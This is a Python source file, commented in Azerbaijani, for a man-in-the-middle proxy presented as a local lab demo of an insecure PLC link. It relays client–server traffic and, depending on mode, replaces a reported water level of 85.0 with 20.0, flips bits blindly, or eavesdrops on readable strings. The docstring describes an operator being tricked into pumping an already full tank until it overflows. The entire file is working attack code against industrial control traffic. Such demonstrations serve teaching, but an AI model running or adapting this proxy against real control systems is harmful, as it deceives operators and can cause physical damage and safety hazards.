"""Hücumçu proksi (Man-in-the-Middle) - YALNIZ lokal laboratoriya üçün.

Klient ilə server arasında dayanır (real şəbəkədə ARP spoofing, səhv marşrut və s. ilə əldə edilir).
Rejimlər (MITM_MODE):
  tamper : serverdən klientə gedən trafikdə su səviyyəsi dəyərinin (85.0) baytlarını axtarıb 20.0 ilə əvəz edir
  blind  : baytları oxumadan, serverdən gələn hər mesajda bir bit çevirir (kor dəyişdirmə)
  passive: yalnız dinləyir

Ssenari: operator çəndə su az olduğunu düşünüb nasosu işə salır, çən isə əslində doludur (daşma təhlükəsi).
"""
import asyncio
import os
import re
import struct

import common as C

TARGET = os.environ.get("MITM_TARGET", "plc-insecure")
MODE = os.environ.get("MITM_MODE", "tamper")
FIND = struct.pack("<d", float(os.environ.get("MITM_FIND", str(C.FROZEN_LEVEL))))
FAKE = struct.pack("<d", float(os.environ.get("MITM_REPLACE", "20.0")))
PRINTABLE = re.compile(rb"[ -~]{7,}")


def log(msg):
    C.say(f"{C.red('[MITM]')} {msg}")


async def pipe(reader, writer, direction, stats):
    chunk_no = 0
    try:
        while True:
            data = await reader.read(65536)
            if not data:
                break
            chunk_no += 1
            stats[direction] += len(data)
            if direction == "s2c":
                for s in PRINTABLE.findall(data)[:6]:
                    text = s.decode()
                    if text not in stats["seen"]:
                        stats["seen"].append(text)
                if MODE == "tamper" and FIND in data:
                    n = data.count(FIND)
                    data = data.replace(FIND, FAKE)
                    stats["tampered"] += n
                    log(C.yellow(f"serverdən gələn mesajda 85.0 dəyəri TAPILDI və 20.0 ilə əvəz edildi ({n}x)"))
                elif MODE == "blind" and chunk_no >= 3 and len(data) > 60:
                    b = bytearray(data)
                    b[len(b) // 2] ^= 0x01
                    data = bytes(b)
                    stats["tampered"] += 1
                    log(C.yellow(f"mesajın içində 1 bit çevrildi (baytlar oxunmadan, 'kor' dəyişdirmə), mesaj #{chunk_no}"))
            writer.write(data)
            await writer.drain()
    except (ConnectionError, asyncio.CancelledError):
        pass
    finally:
        try:
            writer.close()
        except Exception:  # noqa: BLE001
            pass


async def handle(creader, cwriter):
    peer = cwriter.get_extra_info("peername")
    log(f"klient qoşuldu {peer[0]} -> {TARGET}:{C.PORT}   rejim={MODE}")
    try:
        sreader, swriter = await asyncio.open_connection(TARGET, C.PORT)
    except OSError as exc:
        log(f"serverə qoşulmaq alınmadı: {exc}")
        cwriter.close()
        return
    stats = {"c2s": 0, "s2c": 0, "tampered": 0, "seen": []}
    await asyncio.gather(pipe(creader, swriter, "c2s", stats), pipe(sreader, cwriter, "s2c", stats))
    log(f"bağlantı bağlandı. klient->server {stats['c2s']} bayt, server->klient {stats['s2c']} bayt")
    log(f"dəyişdirilmiş mesaj sayı: {stats['tampered']}")
    if stats["seen"]:
        log("hücumçunun trafikdə OXUYA BİLDİYİ mətnlər: " + " | ".join(stats["seen"][:6]))


async def main():
    server = await asyncio.start_server(handle, "0.0.0.0", C.PORT)
    log(f"proksi işləyir: 0.0.0.0:{C.PORT} -> {TARGET}:{C.PORT}   rejim={MODE}")
    async with server:
        await server.serve_forever()


if __name__ == "__main__":
    asyncio.run(main())
